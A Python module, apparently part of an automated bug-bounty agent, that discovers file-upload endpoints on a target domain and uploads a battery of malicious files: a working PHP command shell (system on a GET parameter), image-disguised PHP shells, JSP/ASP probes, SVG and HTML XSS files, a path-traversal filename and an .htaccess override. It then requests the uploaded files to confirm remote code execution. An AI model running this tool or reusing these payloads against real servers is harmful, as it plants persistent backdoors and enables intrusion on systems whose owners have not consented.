"""
Bug Bounty Agent - File Upload Attack
Extension bypass, content-type tricks, web shell disguised as image.
If they let you upload files, you can own the server.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import io
import logging
import re
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# Malicious file payloads
UPLOAD_PAYLOADS = {
    # PHP web shells (disguised)
    "php_shell.php": {
        "content": b'<?php echo "UPLOAD_TEST_SUCCESS"; system($_GET["cmd"]); ?>',
        "content_type": "application/x-php",
        "purpose": "PHP web shell",
    },
    "shell.php.jpg": {
        "content": b'\xff\xd8\xff\xe0<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "image/jpeg",
        "purpose": "PHP shell with JPEG magic bytes",
    },
    "shell.phtml": {
        "content": b'<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "application/x-php",
        "purpose": "PHP alternative extension",
    },
    "shell.php5": {
        "content": b'<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "application/x-php",
        "purpose": "PHP5 extension bypass",
    },
    "shell.phar": {
        "content": b'<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "application/x-php",
        "purpose": "PHAR extension bypass",
    },
    # JSP shell
    "shell.jsp": {
        "content": b'<% out.println("UPLOAD_TEST_SUCCESS"); %>',
        "content_type": "application/x-jsp",
        "purpose": "JSP web shell",
    },
    # ASP shell
    "shell.asp": {
        "content": b'<% Response.Write("UPLOAD_TEST_SUCCESS") %>',
        "content_type": "application/x-asp",
        "purpose": "ASP web shell",
    },
    "shell.aspx": {
        "content": b'<%@ Page Language="C#" %><% Response.Write("UPLOAD_TEST_SUCCESS"); %>',
        "content_type": "application/x-aspx",
        "purpose": "ASPX web shell",
    },
    # SVG with XSS
    "xss.svg": {
        "content": b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg"><script>alert("UPLOAD_XSS")</script></svg>',
        "content_type": "image/svg+xml",
        "purpose": "SVG with embedded JavaScript (XSS)",
    },
    # HTML file
    "xss.html": {
        "content": b'<html><body><script>alert("UPLOAD_XSS")</script></body></html>',
        "content_type": "text/html",
        "purpose": "HTML file (stored XSS)",
    },
    # Path traversal in filename
    "../../etc/passwd": {
        "content": b"UPLOAD_TEST",
        "content_type": "text/plain",
        "purpose": "Path traversal in filename",
    },
    # Double extension
    "shell.php.png": {
        "content": b'\x89PNG\r\n\x1a\n<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "image/png",
        "purpose": "PHP shell with PNG magic bytes and double extension",
    },
    # Null byte (old servers)
    "shell.php%00.jpg": {
        "content": b'<?php echo "UPLOAD_TEST_SUCCESS"; ?>',
        "content_type": "image/jpeg",
        "purpose": "Null byte extension bypass",
    },
    # .htaccess to make .txt execute PHP
    ".htaccess": {
        "content": b'AddType application/x-httpd-php .txt',
        "content_type": "text/plain",
        "purpose": ".htaccess override (make .txt files execute as PHP)",
    },
}


async def find_upload_forms(domain: str, endpoints: list[str], forms: list[dict]) -> list[dict]:
    """Find file upload endpoints."""
    upload_endpoints = []

    # Check forms for file inputs
    for form in forms:
        action = form.get("action", "")
        fields = form.get("fields", [])
        if any(f.lower() in ("file", "upload", "image", "photo", "document", "attachment", "avatar", "picture") for f in fields):
            upload_endpoints.append({
                "url": action,
                "type": "form",
                "file_field": next((f for f in fields if f.lower() in ("file", "upload", "image", "photo", "document", "attachment", "avatar", "picture")), "file"),
            })

    # Check common upload paths
    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    upload_paths = [
        "/upload", "/api/upload", "/api/v1/upload", "/file/upload",
        "/image/upload", "/media/upload", "/attachment/upload",
        "/api/files", "/api/images", "/api/media",
        "/admin/upload", "/api/v1/files",
    ]

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for path in upload_paths:
            url = f"{base_url}{path}"
            try:
                # Check if endpoint exists
                resp = await client.options(url)
                if resp.status_code < 405:
                    upload_endpoints.append({
                        "url": url,
                        "type": "api",
                        "file_field": "file",
                    })
                    continue

                resp = await client.get(url, follow_redirects=True)
                if resp.status_code == 200 and ("upload" in resp.content.decode('utf-8', errors='replace').lower() or "file" in resp.content.decode('utf-8', errors='replace').lower()):
                    upload_endpoints.append({
                        "url": url,
                        "type": "page",
                        "file_field": "file",
                    })

            except Exception:
                pass

    # Also check endpoints from crawl
    for ep in endpoints:
        ep_lower = ep.lower()
        if any(w in ep_lower for w in ["/upload", "/file", "/image", "/media", "/attach"]):
            if ep not in [u["url"] for u in upload_endpoints]:
                upload_endpoints.append({"url": ep, "type": "crawled", "file_field": "file"})

    return upload_endpoints


async def test_upload(domain: str, upload_endpoints: list[dict]) -> dict:
    """
    Test file upload vulnerabilities:
    1. Extension bypass (php, phtml, php5, phar)
    2. Content-type manipulation
    3. Magic byte spoofing
    4. Path traversal in filename
    5. SVG/HTML upload for XSS
    6. .htaccess override
    """
    results = {"findings": [], "tested": 0}

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for upload_ep in upload_endpoints[:5]:
            url = upload_ep["url"]
            file_field = upload_ep["file_field"]

            for filename, payload_info in UPLOAD_PAYLOADS.items():
                try:
                    content = payload_info["content"]
                    content_type = payload_info["content_type"]
                    purpose = payload_info["purpose"]

                    # Upload the file
                    files = {file_field: (filename, io.BytesIO(content), content_type)}
                    resp = await client.post(url, files=files, follow_redirects=True)
                    results["tested"] += 1

                    body = resp.content.decode('utf-8', errors='replace').lower()

                    # Check if upload was accepted
                    if resp.status_code in (200, 201):
                        # Check for rejection indicators
                        rejected = any(w in body for w in [
                            "not allowed", "invalid file", "rejected", "forbidden",
                            "file type not", "unsupported", "only images",
                            "extension not", "blocked",
                        ])

                        if not rejected:
                            severity = "critical" if "php" in filename or "jsp" in filename or "asp" in filename else "high" if "svg" in filename or "html" in filename else "medium"

                            # Try to find the uploaded file URL
                            url_match = re.search(r'["\'](https?://[^"\']*' + re.escape(filename.split(".")[0]) + r'[^"\']*)["\']', resp.content.decode('utf-8', errors='replace'))
                            uploaded_url = url_match.group(1) if url_match else ""

                            results["findings"].append({
                                "type": f"File Upload Bypass ({purpose})",
                                "severity": severity,
                                "location": f"POST {url}",
                                "evidence": f"File '{filename}' ({content_type}) was accepted by the server. Purpose: {purpose}." + (f" Uploaded to: {uploaded_url}" if uploaded_url else ""),
                                "payload": f"Filename: {filename} | Content-Type: {content_type}",
                                "remediation": "Whitelist allowed extensions. Validate file content (magic bytes). Store uploads outside webroot. Rename uploaded files. Strip metadata.",
                            })

                            # If we found where it was uploaded, try to access it
                            if uploaded_url and "php" in filename:
                                try:
                                    exec_resp = await client.get(uploaded_url)
                                    if "UPLOAD_TEST_SUCCESS" in exec_resp.content.decode('utf-8', errors='replace'):
                                        results["findings"].append({
                                            "type": "Remote Code Execution via File Upload",
                                            "severity": "critical",
                                            "location": uploaded_url,
                                            "evidence": "Uploaded PHP file is EXECUTABLE on the server. Full RCE achieved.",
                                            "payload": f"Uploaded: {filename} -> Executed at: {uploaded_url}",
                                            "remediation": "CRITICAL: Uploaded files can execute code. Store outside webroot. Disable PHP execution in upload directory.",
                                        })
                                except Exception:
                                    pass

                except Exception:
                    pass

    return results


async def hunt_uploads(domain: str, endpoints: list[str], forms: list[dict]) -> dict:
    """Full file upload hunting pipeline."""
    # Step 1: Find upload endpoints
    upload_endpoints = await find_upload_forms(domain, endpoints, forms)

    if not upload_endpoints:
        return {"findings": [], "tested": 0, "upload_endpoints": 0, "note": "No upload endpoints found"}

    # Step 2: Test them
    results = await test_upload(domain, upload_endpoints)
    results["upload_endpoints"] = len(upload_endpoints)

    return results
